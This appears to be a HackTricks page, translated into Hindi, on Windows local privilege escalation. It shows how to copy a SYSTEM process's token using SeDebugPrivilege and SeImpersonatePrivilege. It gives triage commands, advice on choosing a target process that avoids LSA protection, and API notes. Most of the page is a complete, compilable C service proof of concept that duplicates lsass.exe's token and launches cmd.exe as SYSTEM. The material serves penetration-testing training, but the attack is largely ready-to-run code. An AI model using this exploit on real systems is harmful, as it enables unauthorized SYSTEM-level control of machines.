# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate - टोकन कॉपी करें

{{#include ../../banners/hacktricks-training.md}}

यह पृष्ठ **मैन्युअल टोकन-चोरी** वाले उस तरीके के बारे में है, जिसमें ऐसा **उच्च अखंडता** वाला संदर्भ, जिसके पास पहले से **`SeDebugPrivilege`** और **`SeImpersonatePrivilege`** हैं, एक उपयुक्त **SYSTEM** प्रक्रिया खोलता है, उसका टोकन **डुप्लिकेट** करता है, और उस टोकन के साथ **एक नई प्रक्रिया शुरू करता** है।

अगर आपको केवल किसी विशेषाधिकार-युक्त एडमिन प्रक्रिया से तुरंत `SYSTEM` शेल चाहिए, तो यह भी देखें:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

अगर आपके पास प्रोसेस-हैंडल तक पहुँचने का रास्ता **नहीं** है, लेकिन आपके पास **`SeImpersonatePrivilege`** है, तो आम तौर पर **नेम्ड-पाइप / पोटैटो** वाला तरीका आसान होता है:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>त्वरित जाँच

टोकन-कॉपी वाला तरीका आज़माने से पहले पुष्टि करें कि मौजूदा प्रक्रिया पहले से ही उपयोगी संदर्भ में चल रही है:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- **`SeDebugPrivilege`** की मदद से आप कई **असुरक्षित** SYSTEM प्रक्रियाएँ खोल सकते हैं, भले ही उनकी DACL सामान्यतः आपको ऐसा करने से रोकती हो।
- बाद में **`CreateProcessWithTokenW`** का व्यावहारिक इस्तेमाल **`SeImpersonatePrivilege`** से संभव होता है।
- अगर टोकन-कॉपी वाले तरीके से आपको केवल कमज़ोर या फ़िल्टर किया हुआ SYSTEM टोकन मिलता है, तो किसी **दूसरी SYSTEM प्रक्रिया** से टोकन लें।

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>लक्षित प्रक्रिया सावधानी से चुनें

यह तकनीक आम तौर पर **`lsass.exe`** के साथ दिखाई जाती है, लेकिन आधुनिक Windows में अक्सर यह **गलत लक्ष्य** होता है:

- अगर **LSA Protection / RunAsPPL** सक्षम है, तो **`lsass.exe`** सुरक्षित है और `SeDebugPrivilege` वाली सामान्य एडमिन प्रक्रिया भी उसे नहीं खोल पाएगी।<sup>[[2]](#references)</sup>
- इसके बजाय **गैर-PPL SYSTEM प्रक्रियाएँ** चुनें, जैसे **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`**, या **`svchost.exe`** का कोई शुरुआती इंस्टेंस।
- **सुरक्षित प्रक्रियाएँ** और **`System`** या **`csrss.exe`** जैसी कुछ विशेष प्रक्रियाएँ इस तकनीक के लिए यूज़र-मोड में व्यावहारिक लक्ष्य नहीं हैं।
- टोकन डुप्लिकेट करने से पहले, उन्नत विशेषाधिकारों के साथ चल रहे **Process Hacker / Process Explorer** का उपयोग करके जाँचें कि लक्षित टोकन में वास्तव में वे विशेषाधिकार हैं या नहीं जो आपको चाहिए।

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>व्यवहार में महत्वपूर्ण API विवरण

कई सार्वजनिक PoC में **`PROCESS_ALL_ACCESS`** और **`TOKEN_ALL_ACCESS`** माँगे जाते हैं, लेकिन यह ज़रूरत से अधिक खुलासा करता है। व्यवहार में:

- लक्षित प्रक्रिया को केवल आवश्यक अधिकारों के साथ खोलें (आमतौर पर **`PROCESS_QUERY_INFORMATION`** या **`PROCESS_QUERY_LIMITED_INFORMATION`**)।
- प्रक्रिया बनाने के लिए आवश्यक अधिकारों के साथ टोकन खोलें: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**।
- **`DuplicateTokenEx(..., TokenPrimary, ...)`** का उपयोग करके **प्राथमिक टोकन** बनाएँ; केवल इम्पर्सोनेशन टोकन से नई प्रक्रिया नहीं बनाई जा सकती।
- अगर **`CreateProcessWithTokenW`** **`1314`** त्रुटि के साथ विफल हो, तो **`CreateProcessAsUserW`** का उपयोग करें।
- अगर आप **सेवा / सत्र 0** से प्रक्रिया शुरू करते हैं, तो ध्यान रखें कि **`CreateProcessWithTokenW`** चाइल्ड प्रक्रिया को **कॉलर के सत्र** में ही रखता है। अगर आपको डेस्कटॉप शेल दिखाई देना चाहिए, तो **`CreateProcessAsUserW`** का उपयोग करें और टोकन को इच्छित सत्र में ले जाएँ।<sup>[[1]](#references)</sup>

एक न्यूनतम आधुनिक प्रवाह इस तरह दिखता है:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>पूर्ण सेवा PoC

निम्नलिखित कोड **विशेषाधिकारों `SeDebugPrivilege` और `SeImpersonatePrivilege` का दुरुपयोग करके** **SYSTEM के रूप में चल रही प्रक्रिया** से टोकन कॉपी करता है, जिसके पास **टोकन के सभी विशेषाधिकार** होते हैं। इस स्थिति में, इस प्रिमिटिव के काम करने की पुष्टि के लिए कोड को **Windows सेवा बाइनरी** के रूप में संकलित और उपयोग किया जा सकता है।<sup>[[3]](#references)</sup>

**कोड का मुख्य भाग, जहाँ विशेषाधिकार-वृद्धि होती है,** **`Exploit`** फ़ंक्शन के भीतर है। उस फ़ंक्शन के भीतर आप देख सकते हैं कि **`lsass.exe`** को खोजा जाता है, उसका **टोकन कॉपी किया जाता है**, और अंत में उस टोकन का उपयोग कॉपी किए गए टोकन के सभी विशेषाधिकारों के साथ एक नया **`cmd.exe`** शुरू करने के लिए किया जाता है।

आधुनिक होस्ट पर, अक्सर आप **`lsass.exe`** की जगह कोई दूसरी **गैर-PPL SYSTEM प्रक्रिया** रखना चाहेंगे, जैसे **`winlogon.exe`**, **`wininit.exe`**, या **`services.exe`**।

SYSTEM के रूप में चल रही और जिनके पास टोकन के सभी या अधिकांश विशेषाधिकार हैं, ऐसी अन्य प्रक्रियाएँ हैं: **`services.exe`**, **`svchost.exe`** (शुरुआती कुछ प्रक्रियाओं में से), **`wininit.exe`**, **`csrss.exe`**... याद रखें कि आम तौर पर **आप किसी संरक्षित प्रक्रिया से टोकन कॉपी नहीं कर पाएँगे**।

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [CreateProcessWithTokenW फ़ंक्शन (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [जोड़ी गई LSA सुरक्षा कॉन्फ़िगर करें (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [मेरे प्रोग्राम को सेवा के रूप में चलाना (cboard.cprogramming.com) – PoC द्वारा उपयोग किया गया Windows सेवा ढाँचा](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
